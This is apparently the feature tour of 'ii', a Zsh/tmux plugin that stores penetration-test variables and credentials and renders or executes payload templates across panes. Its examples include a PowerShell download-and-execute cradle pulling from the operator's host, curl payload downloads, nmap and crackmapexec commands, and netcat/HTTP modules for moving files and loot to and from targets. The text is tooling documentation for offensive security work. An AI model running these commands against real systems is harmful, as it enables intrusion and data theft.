# ii, in six features

`ii` is a Zsh plugin for operators who keep notes, variables, payload snippets
and terminal panes in the same workflow. It turns "the IP, the user, the exact
one-liner" into variables you set once, then reuse everywhere: in stored
payloads, in pasted command blocks, in every pane of a tmux session.

The whole public surface is Zsh. Go is an internal helper used only by
opt-in multi-pane combo workflows. The three things you need are `zsh`, `tmux`
and `fzf` (0.59 or newer — the interactive selectors bind
`hide-input`/`show-input`, which older releases reject); platform support is
Linux amd64.

Quick orientation before the tour:

| If you want to know | Read |
| --- | --- |
| Every command and variable rule | [usage.md](usage.md) |
| Payload selection, rendering, execution | [payloads.md](payloads.md) |
| The stored-template token grammar | [payload-schema.md](payload-schema.md) |
| Multi-pane combo workflows | [workflow.md](workflow.md) |
| Modules (`ii m`) in full detail | [modules.md](modules.md) |
| Native `:ii` tmux alias | [tmux-integration.md](tmux-integration.md) |
| Configuration variables | [architecture.md](architecture.md#configuration) |

---

## 1. Variables: set once, stop managing them by hand

The reason ii exists is variable bookkeeping. Every engagement needs a local
host, a remote host, a domain, a port pair, and a set of credentials. Typing
them again into every tool is where mistakes happen, so ii keeps them in one
place: **the current tmux session environment**.

`ii set` writes that session store and exports the value into the shell that
ran the command:

```zsh
ii s lhost 192.0.2.10
ii s rhost 192.0.2.50 rport 445 domain corp.test
ii s user1=alice 'pass1=Summer2026!'
ii ls
```

Setting `rhost` also auto-detects `lhost` from `tun0` with
`ip -4 -o addr show dev tun0`, so the tunnel-side address is filled in for you. If the interface has no IPv4
address (for example, no tunnel is up), `rhost` is still set and ii prompts for
`lhost` in an interactive shell; press Enter to skip and set it later with
`ii sl`. Disable it with `II_AUTO_DETECT_LHOST=0`, or run detection explicitly with
`ii s -d eth0`.

Everything is browsable with fzf. `ii ve` lists populated names first, empty
defaults next, and an `add new variable` row; `j`/`k` move, `i` edits, Enter
copies and closes, `y` copies and stays. `ii g r` is a one-shot "select, copy,
print" for a single value. Nothing here needs Go.

### Shell-compatible values, so notes stay notes

ii deliberately speaks `NAME=VALUE`. `ii vo ./target.env` writes the current
session out as a shell-sourceable dotenv file, and `ii sf ./target.env` reads
one back **without sourcing or evaluating it** — it parses blank lines,
comments, an optional `export` prefix, and the same quoting `ii vo` writes.

That single decision is what makes ii fit into a note-taking workflow: the
values in your note are already valid shell syntax, so nothing has to be
translated on the way in or out.

```zsh
ii vo ./corp.env     # session -> note
$EDITOR ./corp.env   # edit the note
ii sf ./corp.env     # note -> session
```

`ii vo` against an existing file shows a red `-` / blue `+` diff first and asks
what to do: `Y` updates current values and keeps unrelated lines, `C` replaces
all ii-managed entries, anything else aborts. Comments and non-ii dotenv
settings in that file survive both paths.

### Obsidian code block shortcut

ii ships no Obsidian plugin. What it ships is a stable text contract, so an
Obsidian code block can be a *live* part of your notes without being edited.
Two block flavours cover most of it.

**A dotenv block sets the session.** An Obsidian "Shell Commands" / custom
command-style entry can point `ii sf` at the file backing the block, or pipe
the block through a redirect (`/dev/stdin` is read as a path, not sourced):

    ```bash
    rhost=192.0.2.50
    lhost=192.0.2.10
    user1=alice
    pass1=Summer2026!
    ```

```zsh
ii sf ./corp.env
ii sf /dev/stdin < ./corp.env    # piped through input redirection
```

**A shell block renders and executes.** The same block shape feeds
`ii p --input` (render and print), `ii pic` (render and copy) or `ii pie`
(render and execute in this shell):

    ```bash
    evil-winwsx64.exe
    powershell -nop -c "IEX (New-Object Net.WebClient).DownloadString('http://$lhost:8000/a.exe')"
    ```

```zsh
printf '%s\n' 'evil-winwsx64.exe' ':w' | ii pic
```

Streamed input ends at EOF or a standalone `:w` line; a standalone `:q`/`:q!`
cancels. So an Obsidian shortcut that pipes the selected block into
`ii pie` turns a note into an executed command with no copy-paste and no
retyping.

### Rendering: what substitutes, and what deliberately does not

Both stored payloads and pasted input share one token grammar:

| Token | Result |
| --- | --- |
| `$name`, `${name}`, `%name%` | Resolved value |
| `${name:t}` | Resolved, then reduced to basename |
| `${FILE}`, `$Rhost` | Left untouched — the *destination* shell evaluates it |

Resolution prefers a non-empty lowercase shell variable, then the tmux
`ii_<name>` session value. This is textual substitution, not shell parsing:
values are not auto-escaped, and uppercase names are left alone on purpose so
that a Windows PowerShell note can keep `${env:...}`-style expressions intact.
Missing names keep their original token and show up in the report as
`NAME unresolved: kept as TOKEN` in bold red — you always see what did not
resolve before you execute.

Because variables are session state and not shell state, a second pane is a
fresh audience. `ii l` loads everything non-empty into the current shell;
`ii la` broadcasts to panes.

Reference: [usage.md](usage.md), [payload-schema.md](payload-schema.md).

---

## 2. `ii p` — your own cheatsheet, thirty seconds to use

`ii p` opens an fzf selector over every template below `II_PAYLOAD_DIR`,
previews the source at the bottom, and substitutes your current variables.

### The demo

```zsh
ii p nmap
```

`nmap` is not a category, so it becomes the **initial fzf query**. The list
narrows to `script/tools/nmap/nmap`, its source appears in the preview. Press
`e` to execute the selection, confirm `Execute this payload? [Y/Enter]` with
Enter, and the rendered script runs **in your current shell**:

```text
mkdir -p "$(pwd)/enum"
OUTFILE="$(pwd)/enum/nmap-tcp-scan.txt"

echo -e "=== lhost=192.0.2.10, rhost=192.0.2.50 ===" > "$OUTFILE" && \
sudo nmap -p- -Pn -T4 "192.0.2.50" | tee -a "$OUTFILE" && \
...
```

`$rhost` and `$lhost` are already the values you set in step 1. You never
typed an IP here. The results land in `./enum/nmap-tcp-scan.txt`, and because
execution is `eval` in the calling shell, `cd` and variable changes persist.

### Keys

| Key | Action |
| --- | --- |
| `j` / `k` | Move |
| `/` | Search; Esc clears the query and returns to normal mode |
| Enter | Render and print |
| `e` | Execute in this shell, after confirmation |
| `y` | Copy the rendered payload and close |
| `l` / `h` | Expand / collapse the preview |
| `q`, Esc, Ctrl-C | Abort |

In search mode every letter is typed into the filter, including `e` and `y`;
they act only in normal mode.

### Making it *your* cheatsheet

There is no registry, no database and no editor. A payload is a plain text
file below `II_PAYLOAD_DIR`, and its relative path is its identity. Add one:

```text
payloads/script/tools/mine/smb-enum
```

```bash
# description: Enumerate shares on the current target
crackmapexec --exec '/bin/bash' --password "${pass1}" -u "${user1}" --shares "${rhost}"
```

Save the file. It is in the catalog immediately — `ii p smb` finds it,
`ii p` + Enter renders it, `e` runs it. The only convention is the optional
first-line `# description:` line, which is shown in the preview and stripped
from copied output. `# stage:` lines become paste-safe `# --- ... ---`
delimiters for combo documents.

Bundled categories are `all`, `shell`, `script`, `probe`, `linux`, `windows`,
`sqli`, `xss`; exactly one of those words is treated as a path filter, and
anything else is joined with spaces as the fzf query. `sqli` is accepted but
currently ships no template. Probe-style payloads (currently `probe/xss`) live
under the top-level `probe/` category.

### Other things the selector does

- `-o PATH` writes the rendered body to a file atomically (default
  `/www/p/att.txt`) *before* any copy or execution.
- `ii pc` / `ii pe` / `ii pce` open the same selector pre-set to copy or
  execute mode.
- `i` opens the selected payload file in `$EDITOR` (vi by default). When you
  save and quit, the selector reopens with the updated preview, so you can run
  the edited payload immediately with `e`.
- `ii p -w file PATH`, `ln`, `ls`, `search` link and inspect payloads under an
  existing web root (`II_WWW_ROOT`, default `/www`) without starting a server.

Reference: [payloads.md](payloads.md).

---

## 3. tmux holds the session, so you never juggle the clipboard

Once you are working two or three targets at once, the annoying part is not
running commands — it is remembering which IP belongs to which pane, and
re-copying it every time you switch window. ii stores the answer in the tmux
session environment, which every pane of that session can read.

```zsh
tmux new -s corp        # start the engagement in a tmux session
ii s rhost 192.0.2.50
```

`ii s` writes `ii_rhost` into the session environment, so **every other pane
of that session now has the value available to it** — no clipboard, no
re-typing, no second buffer manager. Panes are consumers of one shared store.

That is the whole design, and it produces three behaviours:

**Load into shells on demand.** `ii l` pulls non-empty session values into the
current shell. `ii la` goes further: it lists the panes of the current window
in a multi-select prompt, preselects the ones that look like idle Zsh shells,
and on Enter loads the current shell directly while dispatching a literal `ii l`
plus Enter to the panes you selected.

```zsh
ii la
```

The summary distinguishes local loads, dispatched commands, skips and
failures. "Dispatched" means ii put the text in the pane; it does not prove the
destination shell ran it, so inspect a pane before assuming.

**Split the value across panes by role.** A payload marked `# flow: 1` is a
combo workflow: it has stages, each stage declares a lane (`kali-*` or
`remote-*`), and you bind lanes to panes once:

| Key | Action |
| --- | --- |
| `j`/`l`, `k`/`h` | Next / previous pane |
| `[` / `]` | Previous / next window |
| `1`/`2`/`3` | Activate that lane ordinal and assign the cursor pane |
| Space | Toggle the active lane on the cursor pane |
| Enter | Accept a complete, distinct assignment |
| `q` / Esc | Abort without sending |

Accepted lane bindings are remembered in session option
`@ii_workflow_lane_bindings`, so the second run needs no rebinding. Then each
stage is confirmed one at a time, rendered from a snapshot of the session
values, and delivered to its pane through a named tmux buffer — buffer load,
paste with deletion, one Enter. Payload bytes never go through `send-keys`
arguments, so multi-line commands survive intact. Assigning an occupied pane
swaps bindings, and a missing or changed pane stops the remaining stages
rather than guessing a replacement.

**Send from tmux itself.** Sourcing ii inside tmux installs a server-level
native command alias. Press `Prefix + :`, type `ii`, and the same input editor
as `ii pie` opens in a popup: write or paste a snippet, see the render report,
confirm with `y`, and it is executed in the pane you invoked it from — tmux
values only, never copies. `ii tmux status` reports whether the alias is
installed, stale or in conflict.

Reference: [workflow.md](workflow.md), [tmux-integration.md](tmux-integration.md).

---

## 4. `ii pic` — paste a snippet, get a finished command

Stored payloads are for things you will run again. For everything else — a
command from a note, an ad-hoc chain, a reverse shell you just need *now* —
the `ii p --input` family is the tool:

| Command | Behavior |
| --- | --- |
| `ii p --input` | Render the pasted block and print it |
| `ii pic` | Render it and put it on the clipboard |
| `ii pie` | Render it and execute it in this shell |
| `ii pice` | Confirm, copy, then execute it |

```zsh
ii pic
ii input> curl -s http://$lhost:8000/p/$(basename "${rfile}") -o p.exe
```

On a terminal the ZLE editor shows `ii input> `, Enter submits, Alt-Enter
inserts a newline, Esc cancels, and a bracketed paste keeps a multiline block
in one edit buffer. Piped input ends at EOF or a standalone `:w`:

```zsh
printf '%s\n' 'evil-winwsx64.exe' ':w' | ii pic
COMMAND | ii pic          # here-documents and pipes work the same way
```

Useful details:

- Output is the render report (only when there is one), a
  `----------------------------------------` separator, then the rendered body.
  Only the body is copied.
- `-o PATH` works here too, including the directory and `/www` shorthands.
- Shell values still win over tmux values, so a one-off override works:
  `file=/tmp/drop/x.exe ii pic` renders `${file:t}` as `x.exe` while leaving
  `${FILE}` alone for the destination shell to expand.
- Pasted text is never treated as a stored template: `# description:` and
  `# stage:` metadata conversion does not apply.

`ii pie` and `ii pice` accept no options or positional arguments — use the
long `ii p --input --execute [-o PATH]` / `--copy --execute` forms when you
need `-o`.

This is the feature that makes ii fit Obsidian, Slack threads and ticket
notes: whatever the text source is, the last hop is `… | ii pic`, and the
clipboard already holds the command with the right variables substituted.

Reference: [payloads.md](payloads.md#pasted-input).

---

## 5. Credential slots: `user1 pass1` instead of edited payloads

ii ships named credential pairs in its default name set:

```text
domain lhost rhost lport rport
user1 pass1 user2 pass2 user3 pass3 user4 pass4 user5 pass5
cuser cpass tuser tpass directs
```

The point is not the naming — it is that **a payload never contains a
credential**. A stored template says what to do with `${user1}` and
`${pass1}`; the values live in the session. When the credentials rotate, you
run one command instead of editing every file that mentioned them:

```zsh
ii s user1=svc_backup 'pass1=<new secret>'
```

Now every payload, every pasted block, and every pane that has loaded the
session uses the new pair, because none of them ever held the old one. For
domain work the split is deliberate and self-documenting:

| Pair | Meaning |
| --- | --- |
| `user1`/`pass1` … `user5`/`pass5` | Five ordered slots for the machines you are pivoting through |
| `cuser`/`cpass` | Client-side credentials (a local admin, e.g.) |
| `tuser`/`tpass` | Target-side credentials |
| `directs` | Extra `/etc/hosts` names for `script/config/add-hosts` |

Notes stay cleaner for the same reason: a note can hold

    ```bash
    # crackmapexec against the DC, using slot 1
    crackmapexec --dc-ip "${domain}" -u "${user1}" -p '${pass1}' --shares "${rhost}"
    ```

and the note never becomes stale, because the only thing that changes is the
session. `ii ls user` shows all five slots at once, `ii vo ./corp.env` exports
the whole credential set into a note, and `ii u user1` drops a slot you are
done with. An empty value is equivalent to `unset`, so `ii s user5=`
clears a slot instead of storing a blank one.

Reference: [usage.md](usage.md#state-and-names).

---

## 6. `ii m` — extend ii without forking it

Payloads are text; a module is code. `ii m` loads a Zsh feature package on
demand, runs it in your shell, and hands it the same variable store the rest of
ii uses.

```zsh
ii m                 # module help
ii ml                # list modules with descriptions
ii m ls trans        # filter by name, case-insensitive
ii m fnc upload --os win --shell cmd
```

### The contract

A module is one file, `II_MODULE_DIR/NAME.zsh` (default `${II_ROOT}/module`):

| Element | Rule |
| --- | --- |
| First line | exactly `# ii-module: NAME` |
| Description | optional `# description:` line in the leading comment block |
| Entry | function `ii_module_NAME_run()` (dashes become underscores) |
| Name | `[a-z0-9]+(-[a-z0-9]+)*` |

Modules are discovered as regular non-hidden `*.zsh` files sorted by name, and
sourced **lazily, once per shell**, on first invocation. They then run in the
calling shell, so variable, cwd and function changes persist — the same
ownership model as ordinary payload execution. External binaries are checked at
invocation time, not at load time. Unknown names or malformed identity return
status 2. `-h`/`--help` anywhere belongs to ii help routing, and `ls` is
reserved for listing.

Per the module contract, machine-local configuration belongs in
`$HOME/.config/ii/module/NAME/` — not in tmux session variables, which stay the
shared session-scoped operational store.

### Bundled: `fhttp`

Fast HTTP file delivery in both directions, so you are not retyping a long
`certutil` chain.

```text
ii m fhttp upload   [--os win|lin] [--shell KW] [--lfile PATH] [--rdir DIR] [--lport N] [--pic|-pc [KEYWORD]]
ii m fhttp download [--os win|lin] [--shell KW] [--rfile PATH] [--ldir DIR] [--lport N] [--pic|-pc [KEYWORD]]
```

`--os` (win or lin) is required — an interactive shell prompts for it, a
non-interactive one fails with status 2. `--shell KW` is an optional fuzz
keyword over the full `os/shell/method` path label; empty keeps every method of
the chosen OS. The shell segment of each label picks the printed command set,
the default remote directory and the path-join style. The methods come from a
payload-set directory next to the module file (`<dir>/<os>/<shell>/<method>`,
one template file each), so adding a method is a file edit:

| Shell segment | Methods (payload-set labels) | Default rdir |
| --- | --- | --- |
| `cmd` | `win/cmd/certutil`, `win/cmd/bitsadmin`, `win/cmd/powershell-iwr`, `win/cmd/wget`, `win/cmd/curl` | `%TEMP%` |
| `powershell` | `win/powershell/iwr`, `win/powershell/curl` | `$env:temp` |
| `bash` | `lin/bash/wget`, `lin/bash/curl` | `/tmp` |

Without `--pic`, an interactive shell asks `pick a path? [Enter=all / KW=fuzz /
y=pick]: ` — Enter prints all candidates, a keyword fuzzes them (one match is
copied to the clipboard directly), and `y` opens the fzf command-select where
Enter prints, y copies and i edits then copies. Non-interactive shells just
print everything under a `[ Windows ]` / `[ Linux ]` header. A copy reports the
resolved template variables (`rendered k=v ...`, sorted keys) before confirming
`copied <label> to clipboard`.

`upload` serves the Kali file in the foreground and prints the download
command; `download` runs `uploadserver` and prints the push command so the
target sends loot back into `$PWD/ii-loot`. Variables resolve flag first, then
lowercase shell variable, then live tmux `ii_` value — and `lhost` is required,
so it fails early with a clear reason instead of printing a broken command.
Without `--lport`, ports 81–91 are probed with a real bind test and the first
free one wins; without `--lfile`, an interactive shell asks for the path —
typing one uses it directly, pressing Enter opens an nnn-like directory browser
on `$PWD` (Esc aborts). The port probe runs before that prompt.

### Bundled: `fnc`

The same shape over netcat, for targets where HTTP is filtered or noisy.

```text
ii m fnc upload   [--os win|lin] [--shell KW] [--nc-path PATH] [--lfile P] [--rdir D] [--lport N] [--pic|-pc [KEYWORD]] [--connect]
ii m fnc download [--os win|lin] [--shell KW] [--nc-path PATH] [--rfile P] [--ldir D] [--lport N] [--pic|-pc [KEYWORD]] [--connect]
```

`--os` and `--shell KW` work as in fhttp; a bare `nc` keyword matches
methods across both shells. Multiple methods per shell from its own payload set
(`<dir>/<mode>/<os>/<shell>/<method>`; labels like `win/cmd/powershell-nc`,
`lin/bash/dev-tcp`), port probing over the common nc/reverse-shell ports, and
`-q 0` on the download sender so traditional nc half-closes instead of hanging.
`--nc-path` (the target-side nc) defaults to `nc.exe` for win and `nc` for lin.
`--connect` flips the direction to target-listens-Kali-connects (TLKC), which
requires `rhost` instead of `lhost`; TLKC listen commands are shell-agnostic and
live under `<os>/any/`, so no `--shell` keyword is needed there.

### `--pic` / `-pc` and the shared picker

`--pic [KEYWORD]` (alias `-pc`) picks **one** method from the chosen OS's
payload set and copies just the target-side command — never the Kali server
line — then starts the local backend. The keyword is a case-insensitive
substring match on the `os/shell/method` path label, so `iwr` matches both
`win/powershell/iwr` and `win/cmd/powershell-iwr` (picker) while
`powershell-iwr` pins one entry (direct copy). One match copies directly;
several open an fzf picker over them; none errors with status 2. The copy is
reported the same way as a pick-path copy: `rendered k=v ...`, then
`copied <label> to clipboard`.

Both modules share core helpers, which is the interesting part:

- `ii_pick_dir_file [start_dir]` — an nnn-like directory browser built on fzf
  with no new dependencies: directories first (trailing `/`), files after, and a
  `../` entry once you descend; Enter descends into a directory or selects a
  file, Esc aborts. This is what fhttp's lfile prompt opens on an empty answer.
- `ii_zsh_pick_local_file <namespace> [label:pattern ...]` — one fzf picker for
  any local file. It merges saved bins from `$HOME/.config/ii/module/<namespace>/bins.tsv`
  (editable with `a` add, `e` edit, `d` delete) with keyword entries; a keyword
  runs `locate` and opens a second fzf over the results. fnc uses it as its
  lfile fallback when `--lfile` is missing.
- `ii_pick_method <module> <keyword> <label<TAB>command ...>` — pick one of N
  labeled commands, which is exactly what `--pic` needs.
- `ii_pick_path_flow <module> <entry...>` + `ii_pick_command_select` — the
  pick-path prompt (Enter/KW/y) and the full fzf command-select behind it
  (`/` filter, Enter print, y copy, i edit-then-copy).
- `ii_pick_set_load <set_root> <scan_rel> [strip_rel]` + `ii_pick_render
  <template>` — load a directory of one-command template files into
  `label<TAB>template` entries and substitute `${name}` tokens from
  `II_PICK_VARS`; this is how the modules keep their payload sets.
- `ii_pick_report_vars` — print the `rendered k=v ...` line with every
  substituted token in sorted key order, so a copy shows exactly what was
  resolved.

Because all of these live in the core runtime rather than in the modules, a
module you write yourself gets the same pickers and set loading for free.

Reference: [modules.md](modules.md).

---

## Where to go next

- **Commands and every variable rule** — [usage.md](usage.md)
- **Payload selection, rendering, output, web helpers** — [payloads.md](payloads.md)
- **Authoring templates and the token grammar** — [payload-schema.md](payload-schema.md)
- **Multi-pane combo workflows** — [workflow.md](workflow.md)
- **Loadable modules in full** — [modules.md](modules.md)
- **Native `:ii` alias and popup internals** — [tmux-integration.md](tmux-integration.md)
- **Clipboard backends and diagnostics** — [clipboard.md](clipboard.md)
- **Interactive feature demos** — [demo/index.html](demo/index.html)
- **Known implementation limitations** — [handoff.md](handoff.md#current-limitations)